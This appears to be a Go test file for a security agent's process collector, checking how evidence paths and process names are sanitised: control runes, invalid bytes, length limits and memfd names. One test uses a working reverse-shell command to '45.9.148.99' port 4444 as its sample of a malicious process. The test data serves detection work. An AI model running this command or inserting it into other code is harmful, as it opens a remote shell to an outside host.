package process

import (
	"encoding/json"
	pathpkg "path"
	"strconv"
	"strings"
	"testing"
	"unicode"
	"unicode/utf8"
)

// evidencePathGolden is shared verbatim with the FIM, honeypot and network
// collectors: all four must render the same raw path to the same evidence text.
var evidencePathGolden = []struct {
	name, raw, want string
}{
	{"plain", "/var/www/html/index.php", "/var/www/html/index.php"},
	{"newline", "/var/www/a\nb.php", "/var/www/a�b.php"},
	{"c1 control", "/var/www/a\u0085b.php", "/var/www/a�b.php"},
	{"delete", "/var/www/a\x7f", "/var/www/a�"},
	{"invalid byte", "/var/www/a\xffb.php", "/var/www/a�b.php"},
	{"existing replacement rune", "/var/www/a�b", "/var/www/a�b"},
	{"exact budget", "/" + strings.Repeat("a", 2047), "/" + strings.Repeat("a", 2047)},
	{"over budget", "/" + strings.Repeat("a", 3000), "/" + strings.Repeat("a", 2044) + "…"},
	{"over budget on rune boundary", "/" + strings.Repeat("é", 1500), "/" + strings.Repeat("é", 1022) + "…"},
	{"invalid expansion", "/" + strings.Repeat("\xff", 1000), "/" + strings.Repeat("�", 681) + "…"},
	{"cut after separator", "/" + strings.Repeat("a", 2043) + "/" + strings.Repeat("b", 100), "/" + strings.Repeat("a", 2043) + "/…"},
}

// Executable-only cases: a path the evidence contract cannot carry faithfully
// is omitted instead of being rewritten into a different file name.
var executablePathOmitted = []struct {
	name, raw, want string
}{
	{"empty", "", ""},
	{"relative", "tmp/evil", ""},
	{"memfd with parent component", "/memfd:a/../b", ""},
	{"memfd with double slash", "/memfd:a//b", ""},
	{"trailing space", "/tmp/evil ", ""},
	{"control shields trailing space", "/tmp/evil \x01", "/tmp/evil �"},
	{"newline component", "/tmp/x/\n/evil", "/tmp/x/�/evil"},
}

func TestProcessEvidencePathGolden(t *testing.T) {
	for _, tc := range append(append([]struct{ name, raw, want string }{}, evidencePathGolden...), executablePathOmitted...) {
		if got := processEvidencePath(tc.raw); got != tc.want {
			t.Fatalf("%s: processEvidencePath = %q (%d bytes), want %q", tc.name, got, len(got), tc.want)
		}
	}
}

func processWireText(t *testing.T, value string) string {
	t.Helper()
	blob, err := json.Marshal(value)
	if err != nil {
		t.Fatal(err)
	}
	var decoded string
	if err := json.Unmarshal(blob, &decoded); err != nil {
		t.Fatal(err)
	}
	return decoded
}

// requireProcessEvidenceText mirrors the Center process/network reader
// (validProcessEvidenceText): valid UTF-8, no control rune, no edge whitespace.
func requireProcessEvidenceText(t *testing.T, label, value string, maxBytes int) {
	t.Helper()
	if len(value) > maxBytes || !utf8.ValidString(value) || strings.TrimSpace(value) != value ||
		strings.ContainsFunc(value, unicode.IsControl) {
		t.Fatalf("%s: %q violates the process evidence text contract", label, value)
	}
}

// TestProcessEventEvidenceSurvivesHostileMetadata uses process-chosen comm bytes
// (prctl) and executable paths an unprivileged user can create. Before the fix
// the Center reader rejected these events (C1 controls, an edge space uncovered
// by a stripped control byte, a memfd name that is not a clean path) and a long
// path made the Worker's event insert fail on the trace-key index.
func TestProcessEventEvidenceSurvivesHostileMetadata(t *testing.T) {
	c := New(Config{ProcRoot: "/nonexistent-proc"}, nil)
	shell := "bash -i >& /dev/tcp/45.9.148.99/4444 0>&1"
	long := "/tmp/" + strings.Repeat("Qx7fK2pLm9Zr4tV8/", 170) + "evil"
	cases := []struct {
		name       string
		proc       ProcInfo
		parentComm string
		wantExe    string
	}{
		{"c1 comm", ProcInfo{PID: 41, Comm: "ba\u0085sh", Cmdline: shell, Exe: "/usr/bin/bash"}, "init", "/usr/bin/bash"},
		{"control shields space", ProcInfo{PID: 42, Comm: "\x01 bash", Cmdline: shell, Exe: "/usr/bin/bash"}, "init", "/usr/bin/bash"},
		{"c1 parent comm", ProcInfo{PID: 43, Comm: "bash", Cmdline: shell, Exe: "/usr/bin/bash"}, "sys\u009bd", "/usr/bin/bash"},
		{"memfd deleted", ProcInfo{PID: 44, Comm: "b", Exe: "/memfd:a/../b", ExeDeleted: true}, "init", ""},
		{"newline exe", ProcInfo{PID: 45, Comm: "evil", Cmdline: "evil", Exe: "/tmp/x/\n/evil"}, "init", "/tmp/x/�/evil"},
		{"long exe", ProcInfo{PID: 46, Comm: "evil", Cmdline: "evil", Exe: long}, "init", processEvidencePath(long)},
	}
	for _, tc := range cases {
		tc.proc.PPID, tc.proc.UID, tc.proc.State = 1, 1000, "S"
		byPID := map[int]ProcInfo{tc.proc.PID: tc.proc, 1: {PID: 1, Comm: tc.parentComm, State: "S"}}
		detections := classify(tc.proc, byPID)
		if len(detections) == 0 {
			t.Fatalf("%s: detection lost", tc.name)
		}
		for _, d := range detections {
			event := c.event(tc.proc, d, byPID)
			label := tc.name + "/" + d.ID
			requireProcessEvidenceText(t, label+" process", processWireText(t, event.Entities["process"]), 256)
			parent, ok := event.Data["ppid_comm"].(string)
			if !ok {
				t.Fatalf("%s: ppid_comm missing", label)
			}
			requireProcessEvidenceText(t, label+" parent", processWireText(t, parent), 256)
			exe, ok := event.Data["exe"].(string)
			if !ok || exe != tc.wantExe {
				t.Fatalf("%s: exe = %q, want %q", label, exe, tc.wantExe)
			}
			if exe == "" {
				if _, has := event.Entities["file"]; has || event.TraceKey != "proc:"+strconv.Itoa(tc.proc.PID) {
					t.Fatalf("%s: omitted exe still exposed: %#v", label, event)
				}
				continue
			}
			wire := processWireText(t, exe)
			requireProcessEvidenceText(t, label+" exe", wire, processMaxEvidencePathBytes)
			if !pathpkg.IsAbs(wire) || pathpkg.Clean(wire) != wire || event.Entities["file"] != exe {
				t.Fatalf("%s: exe %q is not a clean absolute evidence path", label, wire)
			}
			if !tc.proc.ExeDeleted && event.TraceKey != exe {
				t.Fatalf("%s: trace %q, want exe %q", label, event.TraceKey, exe)
			}
		}
	}
}

func TestProcessCleanMetadataDropsAllControls(t *testing.T) {
	for raw, want := range map[string]string{
		"bash":          "bash",
		" \tbash\n":     "bash",
		"\x01 bash":     "bash",
		"ba\u0085sh":    "bash",
		"sys\u009bd":    "sysd",
		"kworker \x7f":  "kworker",
		"inv\xffalid":   "inv�alid",
		"\u0085\u0085":  "",
		"[kworker/0:1]": "[kworker/0:1]",
	} {
		if got := processCleanMetadata(raw, 64); got != want {
			t.Fatalf("processCleanMetadata(%q) = %q, want %q", raw, got, want)
		}
	}
}
